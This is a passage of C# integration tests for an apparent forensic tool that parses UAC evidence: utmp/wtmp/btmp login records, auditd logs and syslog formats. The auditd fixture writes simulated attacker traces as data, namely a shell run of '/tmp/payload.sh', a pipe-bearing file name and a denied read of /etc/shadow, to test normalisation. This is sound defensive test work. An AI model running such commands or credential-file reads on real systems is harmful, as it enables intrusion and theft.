                File.WriteAllText(Path.Combine(dir, "hostB", "live_response", "system", "utmpdump_[root]run_utmp.txt"),
                    "[7] [2] [s2] [bravo] [pts/2] [] [10.2.2.2] [2026-07-27T10:00:00,000000+00:00]\r\n",
                    new UTF8Encoding(false));

                // Host A: a current wtmp with one invalid record after the probe is
                // incomplete, so its last.txt must still be parsed.
                Directory.CreateDirectory(Path.Combine(dir, "hostA", "[root]", "var", "log"));
                byte[] wtmp = new byte[0];
                for (int i = 0; i < 120; i++)
                {
                    wtmp = UacSelfTestConcat(wtmp, UacSelfTestBuildLinuxUtmpRecord(
                        7, 100 + i, "pts/3", "w3", "w" + i.ToString(CultureInfo.InvariantCulture), "",
                        tv + i, i == 60 ? 2000000 : 0, new int[4], 0, 0, i));
                }
                File.WriteAllBytes(Path.Combine(dir, "hostA", "[root]", "var", "log", "wtmp"), wtmp);
                File.WriteAllText(Path.Combine(dir, "hostA", "live_response", "system", "last.txt"),
                    "charlie pts/1 Mon Jul 27 18:00:00 2026 - still logged in\r\n", new UTF8Encoding(false));

                // A dated rotation that is not a real date must not outrank a genuine rotation.
                UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride = 120; // 119 valid rows in wtmp + 1 for one rotation
                File.WriteAllBytes(Path.Combine(dir, "hostA", "[root]", "var", "log", "wtmp-99999999"),
                    UacSelfTestBuildLinuxUtmpRecord(7, 9, "pts/9", "fk", "FAKEDATE", "", tv, 0, new int[4], 0, 0, 9));
                File.WriteAllBytes(Path.Combine(dir, "hostA", "[root]", "var", "log", "wtmp.1"),
                    UacSelfTestBuildLinuxUtmpRecord(7, 8, "pts/8", "g1", "GENUINEOLD", "", tv - 86400, 0, new int[4], 0, 0, 8));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride = prevRows;
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(
                    CaseManager.ResolveArtifactPath(c, ArtifactNames.UacLoginEventsCsv));
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "bravo", StringComparison.Ordinal)))
                    throw new InvalidOperationException("Host A's utmp suppressed host B's utmpdump.");
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "charlie", StringComparison.Ordinal)))
                    throw new InvalidOperationException("An incompletely parsed wtmp suppressed last.txt.");
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "GENUINEOLD", StringComparison.Ordinal)))
                    throw new InvalidOperationException("A fake dated rotation took the budget of wtmp.1.");
                if (rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "FAKEDATE", StringComparison.Ordinal)))
                    throw new InvalidOperationException("The fake dated rotation was read before the genuine one.");

                // More than 16 rotations: the warning names the ones not read.
                string many = Path.Combine(Path.GetTempPath(), "ircol_uac_binmany_" + Guid.NewGuid().ToString("N"));
                try
                {
                    string log = Path.Combine(many, "[root]", "var", "log");
                    Directory.CreateDirectory(log);
                    File.WriteAllText(Path.Combine(many, "uac.log"), uacLog, new UTF8Encoding(false));
                    for (int i = 1; i <= 17; i++)
                        File.WriteAllBytes(Path.Combine(log, "wtmp." + i.ToString(CultureInfo.InvariantCulture)),
                            UacSelfTestBuildLinuxUtmpRecord(7, i, "pts/1", "r", "rot" + i.ToString(CultureInfo.InvariantCulture), "",
                                tv - i, 0, new int[4], 0, 0, i));
                    CaseData mc = CaseManager.LoadCaseFromFolder(many);
                    if (mc.LoadWarnings == null || !mc.LoadWarnings.Any(x =>
                            x.IndexOf("1 not read: [root]/var/log/wtmp.17", StringComparison.OrdinalIgnoreCase) >= 0))
                        throw new InvalidOperationException("The rotation-count warning did not name the skipped file.");
                }
                finally
                {
                    TryDeleteDir(many);
                }
                return true;
            }
            finally
            {
                UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride = prevRows;
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_binary_btmp_newest_first_per_kind_budget()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_btmp_cap_" + Guid.NewGuid().ToString("N"));
            int? prevRows = UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride;
            int? prevTextRows = UacLoginEventDeriver.TestMaxTextRowsOverride;
            try
            {
                string logDir = Path.Combine(dir, "[root]", "var", "log");
                string liveSystemDir = Path.Combine(dir, "live_response", "system");
                Directory.CreateDirectory(liveSystemDir);
                File.WriteAllText(Path.Combine(liveSystemDir, "lastlog.txt"),
                    "Username         Port     From             Latest\r\n" +
                    "erin             pts/2    192.0.2.44       Mon Jul 27 18:00:00 +0000 2026\r\n",
                    new UTF8Encoding(false));
                Directory.CreateDirectory(logDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 19:30:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Operating system: linux\r\n",
                    new UTF8Encoding(false));

                const int budget = 5;
                UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride = budget;
                UacLoginEventDeriver.TestMaxTextRowsOverride = budget;
                byte[] btmpBytes = new byte[0];
                long baseTv = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 8, 0, 0, DateTimeKind.Utc));
                for (int i = 0; i < budget + 3; i++)
                {
                    string user = i == budget + 2 ? "NEWEST" : "OLD" + i.ToString(CultureInfo.InvariantCulture);
                    btmpBytes = UacSelfTestConcat(btmpBytes, UacSelfTestBuildLinuxUtmpRecord(
                        7, 1000 + i, "ssh:notty", "f" + i.ToString(CultureInfo.InvariantCulture), user, "",
                        baseTv + i, 0, new int[4], 0, 0, i));
                }
                File.WriteAllBytes(Path.Combine(logDir, "btmp"), btmpBytes);
                byte[] hugeWtmp = new byte[0];
                for (int i = 0; i < budget + 10; i++)
                {
                    hugeWtmp = UacSelfTestConcat(hugeWtmp, UacSelfTestBuildLinuxUtmpRecord(
                        7, 2000 + i, "pts/9", "w" + i.ToString(CultureInfo.InvariantCulture), "wflood" + i.ToString(CultureInfo.InvariantCulture), "",
                        baseTv + i, 0, new int[4], 0, 0, i));
                }
                File.WriteAllBytes(Path.Combine(logDir, "wtmp"), hugeWtmp);

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride = prevRows;
                UacLoginEventDeriver.TestMaxTextRowsOverride = prevTextRows;
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(
                    CaseManager.ResolveArtifactPath(c, ArtifactNames.UacLoginEventsCsv));
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "erin", StringComparison.Ordinal)))
                    throw new InvalidOperationException("Binary rows used up the text-source budget; lastlog.txt row is missing.");
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "NEWEST", StringComparison.Ordinal)))
                    throw new InvalidOperationException("btmp newest record was not kept under per-kind budget.");
                if (rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "OLD0", StringComparison.Ordinal)))
                    throw new InvalidOperationException("Oldest btmp record was kept instead of newest-first budget.");
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "btmp-binary", StringComparison.Ordinal)))
                    throw new InvalidOperationException("btmp-binary rows missing under wtmp load.");
                if (c.LoadWarnings == null || !c.LoadWarnings.Any(x =>
                        x.IndexOf("binary btmp login records were capped", StringComparison.OrdinalIgnoreCase) >= 0))
                    throw new InvalidOperationException("Per-kind btmp cap warning was not recorded.");
                return true;
            }
            finally
            {
                UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride = prevRows;
                UacLoginEventDeriver.TestMaxTextRowsOverride = prevTextRows;
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_binary_wtmp_oversized_tail_window()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_wtmp_tail_" + Guid.NewGuid().ToString("N"));
            long? previousBinaryLimit = UacLoginEventDeriver.TestMaxBinarySourceBytesOverride;
            try
            {
                string wtmpPath = Path.Combine(dir, "[root]", "var", "log");
                Directory.CreateDirectory(wtmpPath);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 19:30:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Operating system: linux\r\n",
                    new UTF8Encoding(false));
                byte[] tailRecords = new byte[0];
                for (int i = 0; i < 10; i++)
                {
                    tailRecords = UacSelfTestConcat(tailRecords, UacSelfTestBuildLinuxUtmpRecord(
                        7, 6000 + i, "pts/9", "tw/0", "tail" + i.ToString(CultureInfo.InvariantCulture), "",
                        UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 12, 0, i, DateTimeKind.Utc)), 0,
                        new int[4], 0, 0, i + 1));
                }
                File.WriteAllBytes(Path.Combine(wtmpPath, "wtmp-20260728"), tailRecords);
                UacLoginEventDeriver.TestMaxBinarySourceBytesOverride = UtmpRecordSizeForSelfTest * 3L;
                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                UacLoginEventDeriver.TestMaxBinarySourceBytesOverride = previousBinaryLimit;
                string csvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacLoginEventsCsv);
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(csvPath);
                int tailRows = rows.Count(x =>
                    CorrelationCsvHelper.Get(x, "User").StartsWith("tail", StringComparison.Ordinal));
                if (tailRows != 3)
                    throw new InvalidOperationException("Oversized wtmp tail window did not retain only the last three records.");
                if (c.LoadWarnings == null || !c.LoadWarnings.Any(x =>
                        x.IndexOf("earlier records were skipped", StringComparison.OrdinalIgnoreCase) >= 0))
                    throw new InvalidOperationException("Oversized wtmp tail warning was not recorded.");
                return true;
            }
            finally
            {
                UacLoginEventDeriver.TestMaxBinarySourceBytesOverride = previousBinaryLimit;
                TryDeleteDir(dir);
            }
        }

        private const int UtmpRecordSizeForSelfTest = 384;

        private static long UacSelfTestUnixSeconds(DateTime utc)
        {
            return (long)(utc.ToUniversalTime() - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
        }

        private static byte[] UacSelfTestConcat(byte[] left, byte[] right)
        {
            byte[] combined = new byte[left.Length + right.Length];
            if (left.Length > 0)
                Buffer.BlockCopy(left, 0, combined, 0, left.Length);
            if (right.Length > 0)
                Buffer.BlockCopy(right, 0, combined, left.Length, right.Length);
            return combined;
        }

        private static int[] UacSelfTestIpv4Words(string address)
        {
            byte[] bytes = IPAddress.Parse(address).GetAddressBytes();
            int w0 = BitConverter.ToInt32(new byte[] { bytes[0], bytes[1], bytes[2], bytes[3], 0, 0, 0, 0 }, 0);
            return new int[] { w0, 0, 0, 0 };
        }

        private static int[] UacSelfTestIpv6Words(string address)
        {
            byte[] bytes = IPAddress.Parse(address).GetAddressBytes();
            int[] words = new int[4];
            for (int i = 0; i < 4; i++)
                words[i] = BitConverter.ToInt32(bytes, i * 4); // written back little-endian: raw network-order bytes on disk
            return words;
        }

        private static byte[] UacSelfTestBuildLinuxUtmpRecord(short utType, int pid, string line, string id,
            string user, string host, long tvSec, int tvUsec, int[] addrWords, short eTermination, short eExit,
            int session)
        {
            return UacSelfTestBuildLinuxUtmpRecord(utType, pid, line, id,
                string.IsNullOrEmpty(user) ? null : Encoding.UTF8.GetBytes(user), host, tvSec, tvUsec,
                addrWords, eTermination, eExit, session);
        }

        private static byte[] UacSelfTestBuildLinuxUtmpRecord(short utType, int pid, string line, string id,
            byte[] userBytes, string host, long tvSec, int tvUsec, int[] addrWords, short eTermination, short eExit,
            int session)
        {
            var record = new byte[UtmpRecordSizeForSelfTest];
            using (var ms = new MemoryStream(record))
            using (var bw = new BinaryWriter(ms))
            {
                bw.Write(utType);
                bw.Write((short)0);
                bw.Write(pid);
                UacSelfTestWriteFixedField(bw, line, 32);
                UacSelfTestWriteFixedField(bw, id, 4);
                if (userBytes == null)
                    UacSelfTestWriteFixedField(bw, "", 32);
                else
                    UacSelfTestWriteFixedBytes(bw, userBytes, 32);
                UacSelfTestWriteFixedField(bw, host, 256);
                ms.Position = 332;
                bw.Write(eTermination);
                bw.Write(eExit);
                bw.Write(session);
                bw.Write((int)tvSec);
                bw.Write(tvUsec);
                for (int i = 0; i < 4; i++)
                    bw.Write(addrWords != null && i < addrWords.Length ? addrWords[i] : 0);
            }
            return record;
        }

        private static void UacSelfTestWriteFixedField(BinaryWriter bw, string value, int length)
        {
            UacSelfTestWriteFixedBytes(bw, Encoding.UTF8.GetBytes(value ?? ""), length);
        }

        private static void UacSelfTestWriteFixedBytes(BinaryWriter bw, byte[] bytes, int length)
        {
            int copy = Math.Min(length, bytes != null ? bytes.Length : 0);
            if (copy > 0)
                bw.Write(bytes, 0, copy);
            for (int i = copy; i < length; i++)
                bw.Write((byte)0);
        }

        private static bool AnalyzeFolder_uac_auditd_groups_compound_events_and_decodes_commands()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_audit_" + Guid.NewGuid().ToString("N"));
            try
            {
                string auditDir = Path.Combine(dir, "[root]", "var", "log", "audit");
                Directory.CreateDirectory(auditDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-28 00:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-28 00:00:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-28 00:00:00 +0000 INF Hostname: UAC-AUDIT-01\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(auditDir, "audit.log"),
                    "type=SYSCALL msg=audit(1700000000.123:42): arch=c000003e syscall=59 success=yes exit=0 items=1 ppid=900 pid=901 auid=1000 uid=1000 euid=0 tty=pts0 ses=7 comm=\"bash\" exe=\"/usr/bin/bash\" key=\"exec-monitor\"\r\n" +
                    "type=USER_LOGIN msg=audit(1700000001.456:43): pid=111 uid=0 auid=1000 ses=8 msg='op=login acct=\"alice\" exe=\"/usr/sbin/sshd\" hostname=client.example addr=198.51.100.7 terminal=/dev/pts/1 res=success'\r\n" +
                    "type=EXECVE msg=audit(1700000000.123:42): argc=3 a0=2F62696E2F7368 a1=\"-c\" a2=6964\r\n" +
                    "type=CWD msg=audit(1700000000.123:42): cwd=\"/tmp\"\r\n" +
                    "type=PATH msg=audit(1700000000.123:42): item=0 name=\"/tmp/payload.sh\" inode=123 dev=08:01 mode=0100755\r\n" +
                    "type=PATH msg=audit(1700000000.123:42): item=1 name=\"/tmp/pay|load.sh\" inode=124 dev=08:01 mode=0100755\r\n" +
                    "type=EOE msg=audit(1700000000.123:42):\r\n" +
                    "type=AVC msg=audit(1700000002.789:44): avc: denied { read open } for pid=901 comm=\"bash\" path=\"/etc/shadow\" scontext=user_u:user_r:user_t:s0 tcontext=system_u:object_r:shadow_t:s0 tclass=file\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(auditDir, "audit.log.corrupt"),
                    "this is not an audit event\r\n" +
                    "type=SYSCALL missing-msg-and-event-id\r\n",
                    new UTF8Encoding(false));
                using (var compressedFile = new FileStream(
                    Path.Combine(auditDir, "audit.log.1.gz"), FileMode.Create,
                    FileAccess.Write, FileShare.None))
                using (var compressed = new GZipStream(compressedFile, CompressionMode.Compress))
                using (var writer = new StreamWriter(compressed, new UTF8Encoding(false)))
                {
                    writer.WriteLine("type=USER_AUTH msg=audit(1700000003.100:45): pid=112 uid=0 auid=1001 ses=9 msg='op=PAM:authentication acct=\"bob\" exe=\"/usr/sbin/sshd\" hostname=failed.example addr=203.0.113.55 terminal=ssh res=failed'");
                }

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC audit evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacAuditEventsCsv);
                if (!File.Exists(csvPath))
                    throw new InvalidOperationException("UAC audit canonical CSV was not created.");
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(csvPath);
                Dictionary<string, string> exec = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "AuditEventId"),
                        "1700000000.123:42", StringComparison.Ordinal));
                if (exec == null)
                    throw new InvalidOperationException("Compound EXECVE audit event was not emitted.");
                if (!string.Equals(CorrelationCsvHelper.Get(exec, "Action"),
                        "ProcessExecutionObserved", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(exec, "CommandLine"),
                        "/bin/sh -c id", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(exec, "WorkingDirectory"),
                        "/tmp", StringComparison.Ordinal) ||
                    CorrelationCsvHelper.Get(exec, "TargetPaths").IndexOf(
                        "/tmp/payload.sh", StringComparison.Ordinal) < 0 ||
                    CorrelationCsvHelper.Get(exec, "TargetPaths").IndexOf(
                        "/tmp/pay\\|load.sh", StringComparison.Ordinal) < 0 ||
                    CorrelationCsvHelper.Get(exec, "RecordTypes").IndexOf(
                        "EXECVE", StringComparison.Ordinal) < 0 ||
                    !string.Equals(CorrelationCsvHelper.Get(exec, "TimeUtc"),
                        "2023-11-14T22:13:20.1230000Z", StringComparison.Ordinal))
                    throw new InvalidOperationException("Compound audit fields were not merged: " +
                        string.Join(" | ", exec.Select(x => x.Key + "=" + x.Value).ToArray()));

                Dictionary<string, string> login = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "AuditEventId"),
                        "1700000001.456:43", StringComparison.Ordinal));
                if (login == null ||
                    !string.Equals(CorrelationCsvHelper.Get(login, "Action"),
                        "LoginSucceeded", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(login, "User"),
                        "alice", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(login, "RemoteAddress"),
                        "198.51.100.7", StringComparison.Ordinal))
                    throw new InvalidOperationException("Nested USER_LOGIN fields were not normalized.");

                Dictionary<string, string> avc = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "AuditEventId"),
                        "1700000002.789:44", StringComparison.Ordinal));
                if (avc == null ||
                    !string.Equals(CorrelationCsvHelper.Get(avc, "Action"),
                        "AccessControlDecisionObserved", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(avc, "SELinuxDecision"),
                        "denied", StringComparison.Ordinal) ||
                    CorrelationCsvHelper.Get(avc, "TargetPaths").IndexOf(
                        "/etc/shadow", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("SELinux AVC event was not normalized.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                string[] evidenceRows = evidenceIndex.Split(new string[] { "\r\n", "\n" },
                    StringSplitOptions.RemoveEmptyEntries);
                string validAudit = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("audit.log\"", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(validAudit) ||
                    validAudit.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid audit log was not marked normalized-source.");
                string corruptAudit = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("audit.log.corrupt", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(corruptAudit) ||
                    corruptAudit.IndexOf("\"indexed-raw\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Malformed audit log was not retained as indexed-raw.");
                string compressedAudit = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("audit.log.1.gz", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(compressedAudit) ||
                    compressedAudit.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid gzip audit log was not marked normalized-source.");

                FactStore store = FactStore.BuildFromCase(c);
                Fact execFact = store.Facts.FirstOrDefault(x =>
                    x.Source == UacAuditEventNormalizer.SourceName &&
                    string.Equals(x.Action, "ProcessExecutionObserved", StringComparison.Ordinal) &&
                    HasEntity(x, "AuditEventId", "1700000000.123:42"));
                if (execFact == null ||
                    !HasEntity(execFact, "Path", "/usr/bin/bash") ||
                    !HasEntity(execFact, "Path", "/tmp/payload.sh") ||
                    !HasEntity(execFact, "Path", "/tmp/pay|load.sh") ||
                    !HasEntity(execFact, "AuditUserId", "1000") ||
                    !HasEntity(execFact, "ParentProcessId", "900"))
                    throw new InvalidOperationException("Audit execution fact entities were incomplete.");

                Fact loginFact = store.Facts.FirstOrDefault(x =>
                    x.Source == UacAuditEventNormalizer.SourceName &&
                    string.Equals(x.Action, "LoginSucceeded", StringComparison.Ordinal) &&
                    HasEntity(x, "User", "alice") &&
                    HasEntity(x, "RemoteIP", "198.51.100.7"));
                if (loginFact == null || loginFact.Time.Year != 2023)
                    throw new InvalidOperationException("Audit login fact was not emitted with event time.");
                Fact failedAuthFact = store.Facts.FirstOrDefault(x =>
                    x.Source == UacAuditEventNormalizer.SourceName &&
                    string.Equals(x.Action, "AuthenticationFailed", StringComparison.Ordinal) &&
                    HasEntity(x, "User", "bob") &&
                    HasEntity(x, "RemoteIP", "203.0.113.55"));
                if (failedAuthFact == null)
                    throw new InvalidOperationException("Compressed audit authentication fact was not emitted.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC audit integration test failed: " +
                    (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_system_logs_parse_rfc_formats_without_inventing_time()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_syslog_" + Guid.NewGuid().ToString("N"));
            try
            {
                string linuxLogDir = Path.Combine(dir, "[root]", "var", "log");
                string macLogDir = Path.Combine(dir, "[root]", "private", "var", "log");
                Directory.CreateDirectory(linuxLogDir);
                Directory.CreateDirectory(macLogDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-28 10:00:00 +0800 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-28 10:00:00 +0800 INF Operating system: linux\r\n" +
                    "2026-07-28 10:00:00 +0800 INF Hostname: UAC-SYSLOG-01\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(linuxLogDir, "syslog"),
                    "<34>1 2026-07-28T01:02:03.123456+00:00 host1 sshd 123 ID47 [exampleSDID@32473 iut=\"3\" eventSource=\"Application\"] Accepted publickey for alice\r\n" +
                    "2026-07-28T09:02:05+08:00 host1 app[77]: completed task\r\n" +
                    "<13>Jul 28 09:02:04 host1 kernel[42]: device attached\r\n" +
                    "2026-07-28T09:02:07+08:00 host1 longmsg[88]: " +
                    new string('x', 5000) + "\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(macLogDir, "system.log"),
                    "Jul 28 09:03:04 mac1 loginwindow[100] <Notice>: session opened\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(linuxLogDir, "kern.log.bad"),
                    "this line has no supported timestamp or syslog envelope\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(linuxLogDir, "auth.log"),
                    "Jul 28 09:04:05 host1 sshd[222]: Accepted publickey for bob from 203.0.113.10 port 22 ssh2\r\n",
                    new UTF8Encoding(false));
                using (var compressedFile = new FileStream(
                    Path.Combine(linuxLogDir, "messages.1.gz"), FileMode.Create,
                    FileAccess.Write, FileShare.None))
                using (var compressed = new GZipStream(compressedFile, CompressionMode.Compress))
                using (var writer = new StreamWriter(compressed, new UTF8Encoding(false)))
                {
                    writer.WriteLine("<30>1 2026-07-28T01:02:06Z host1 daemon 55 MSG - service ready");
                }

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC system-log evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacSystemLogEventsCsv);
                if (!File.Exists(csvPath))
                    throw new InvalidOperationException("UAC system-log canonical CSV was not created.");
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(csvPath);
                if (rows.Count != 6)
                    throw new InvalidOperationException("Unexpected system-log row count: " +
                        rows.Count.ToString(CultureInfo.InvariantCulture));

                Dictionary<string, string> rfc5424 = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "MessageId"), "ID47",
                        StringComparison.Ordinal));
                if (rfc5424 == null ||
                    !string.Equals(CorrelationCsvHelper.Get(rfc5424, "TimeUtc"),
                        "2026-07-28T01:02:03.1234560Z", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(rfc5424, "Facility"),
                        "auth", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(rfc5424, "Severity"),
                        "crit", StringComparison.Ordinal) ||
                    CorrelationCsvHelper.Get(rfc5424, "Details").IndexOf(
                        "structured_data=", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("RFC5424 fields were not normalized.");

                Dictionary<string, string> iso = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Program"), "app",
                        StringComparison.Ordinal));
                if (iso == null ||
                    !string.Equals(CorrelationCsvHelper.Get(iso, "TimeUtc"),
                        "2026-07-28T01:02:05.0000000Z", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(iso, "ProcessId"),
                        "77", StringComparison.Ordinal))
                    throw new InvalidOperationException("ISO system-log fields were not normalized.");

                Dictionary<string, string> truncated = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Program"), "longmsg",
                        StringComparison.Ordinal));
                if (truncated == null ||
                    CorrelationCsvHelper.Get(truncated, "Message").Length != 4096 ||
                    CorrelationCsvHelper.Get(truncated, "Details").IndexOf(
                        "message_truncated=true", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Long system-log message was not bounded with provenance.");

                Dictionary<string, string> yearless = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Program"), "kernel",
                        StringComparison.Ordinal));
                if (yearless == null ||
                    !string.IsNullOrEmpty(CorrelationCsvHelper.Get(yearless, "TimeUtc")) ||
                    !string.Equals(CorrelationCsvHelper.Get(yearless, "TimeParseStatus"),
                        "local-time-year-and-offset-unavailable", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(yearless, "Facility"),
                        "user", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(yearless, "Severity"),
                        "notice", StringComparison.Ordinal))
                    throw new InvalidOperationException("RFC3164 time/PRI safeguards were not preserved.");

                if (rows.Any(x => CorrelationCsvHelper.Get(x, "SourcePath").IndexOf(
                    "auth.log", StringComparison.OrdinalIgnoreCase) >= 0))
                    throw new InvalidOperationException("auth.log was duplicated into generic system-log rows.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                string[] evidenceRows = evidenceIndex.Split(new string[] { "\r\n", "\n" },
                    StringSplitOptions.RemoveEmptyEntries);
                string validSyslog = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("/syslog\"", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(validSyslog) ||
                    validSyslog.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid syslog was not marked normalized-source.");
                string compressedLog = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("messages.1.gz", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(compressedLog) ||
                    compressedLog.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid gzip system log was not marked normalized-source.");
                string corruptLog = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("kern.log.bad", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(corruptLog) ||
                    corruptLog.IndexOf("\"indexed-raw\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Unsupported system-log lines were not retained as indexed-raw.");

                FactStore store = FactStore.BuildFromCase(c);
                Fact timed = store.Facts.FirstOrDefault(x =>
                    x.Source == UacSystemLogNormalizer.SourceName &&
                    HasEntity(x, "ProgramName", "sshd") &&
                    HasEntity(x, "ProcessId", "123") &&
                    HasEntity(x, "Computer", "host1"));
                if (timed == null || timed.Time.Year != 2026 ||
                    timed.Details.IndexOf("Accepted publickey", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Timed system-log fact was not emitted.");

                Fact untimed = store.Facts.FirstOrDefault(x =>
                    x.Source == UacSystemLogNormalizer.SourceName &&
                    HasEntity(x, "ProgramName", "kernel"));
                if (untimed == null || untimed.Time != DateTime.MinValue ||
                    !untimed.FallbackUsed ||
                    untimed.ParserNote.IndexOf("no UTC value was invented",
                        StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Yearless system-log fact invented a timeline time.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC system-log integration test failed: " +
                    (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_packages_normalize_inventory_and_time_semantics()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_packages_" +
                Guid.NewGuid().ToString("N"));
            string untimedDir = Path.Combine(Path.GetTempPath(), "ircol_uac_packages_untimed_" +
                Guid.NewGuid().ToString("N"));
            try
            {
                string packages = Path.Combine(dir, "live_response", "packages");
                Directory.CreateDirectory(packages);
